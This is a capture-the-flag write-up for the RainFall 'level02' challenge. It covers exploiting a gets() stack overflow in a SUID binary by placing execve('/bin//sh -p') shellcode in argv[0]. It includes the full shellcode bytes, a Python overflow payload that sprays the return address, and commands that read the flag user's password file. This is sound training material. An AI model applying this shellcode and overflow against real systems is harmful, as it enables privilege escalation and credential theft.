# RainFall level02 — `dixie` (shellcode in argv[0] + stack BOF)

- **Goal**: Exploit the SUID binary `/home/level02/dixie` (SUID flag02, uid 1019) to get a shell and read `/home/flag02/.pass`.
- **Flag**: *(printed at runtime — `[+] flag: ...`)*
- **Vulnerability**: `gets()` stack buffer overflow.
- **Technique**: overwrite the return address with the address of **shellcode carried in `argv[0]`**, running `execve("/bin//sh", ["/bin//sh","-p"], NULL)`.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| NX | None (executable stack) | Run stack shellcode directly → no ret2libc |
| Stack Canary | None | Direct return-address overwrite |
| PIE | None (0x400000) | Binary addresses fixed |
| ASLR | Disabled (`=0`) | `argv[0]` address predictable |

> From level03 on, NX is enabled and we switch to ret2libc. level02 has **No NX**, so the classic "put shellcode on the stack and jump" works.

---

## 2. Core technique — why put shellcode in `argv[0]`

- The kernel places `argv`/`envp` strings **near the top of the stack** → `argv[0]` (our shellcode) lands at a **knowable stack address** (`SC_ADDR`).
- The overflow input then only needs **an address**, freeing us from `gets()`'s `0x0a` restriction and from worrying where shellcode sits inside a buffer.
- **Determinism**: the `argv[0]` address shifts with the size of `argv`/`envp`, so run the exploit in the **same environment** (`env={}`, `argv=[shellcode]`) used to measure `SC_ADDR`.

```python
SC_ADDR = 0x7fffffffefb9    # stack address of argv[0] (measured with ASLR off + env={})
```

---

## 3. Shellcode — `execve("/bin//sh", ["/bin//sh","-p"], NULL)` (27B, NUL-free)

```nasm
31f6                xor  esi, esi
56                  push rsi
48bb2f62696e2f2f7368 mov rbx, "/bin//sh"      ; double slash = exactly 8 bytes
53 54 5f            push rbx; push rsp; pop rdi
31c0 66b82d70       xor eax,eax; mov ax,0x702d ; "-p"
50 56               push rax; push rsi
488d442408 50 57    lea rax,[rsp+8]; push rax; push rdi  ; argv
4889e6 31d2         mov rsi,rsp; xor edx,edx
31c0 b03b 0f05      mov al,0x3b; syscall       ; execve
```

> `-p`: flag that stops `sh`/`dash` from dropping euid to the real uid → keeps euid=flag02, so no `setreuid`.

---

## 4. Exploit

```python
# Spray the shellcode address 8x over the saved-rbp/return region + 1 pad byte + gets terminator
OVERFLOW = p64(SC_ADDR) * 8 + bytes([0x78]) + b"\n"
# argv[0] = shellcode, point executable at the real binary, env={} to reproduce the measured env
deliver(OVERFLOW, argv=[SC], executable=TARGET, env={})
```

- On `leave; ret`, `pop rbp` consumes one `SC_ADDR` and `ret` jumps to the next → runs the `argv[0]` shellcode on the stack.
- The 8x spray overwrites the return slot even without knowing the exact offset.
- Once the shell is up, wait `SEP_DELAY` (0.5s) then feed `id; cat /home/flag02/.pass; echo ===DONE===; exit` (avoids `gets` read-ahead).

**Result:**
```
uid=... euid=1019(flag02) ...
<flag02 32 chars>
```

---

## 5. Likely Q&A

- **Why shellcode in argv[0]?** → It lands at a knowable stack address; the input carries only the address, dodging `gets`'s `0x0a` restriction.
- **Why is SC_ADDR env-dependent?** → `argv`/`envp` size shifts the `argv[0]` position → reproduce with `env={}` + identical argv.
- **Why no setreuid?** → `sh -p` keeps euid=flag02.
- **Difference from level03?** → level02 has No NX (shellcode); level03 onward has NX (ret2libc).

## References
- `execve(2)`: https://man7.org/linux/man-pages/man2/execve.2.html
- Shellcode via argv/env: https://ir0nstone.gitbook.io/notes/types/stack/shellcode
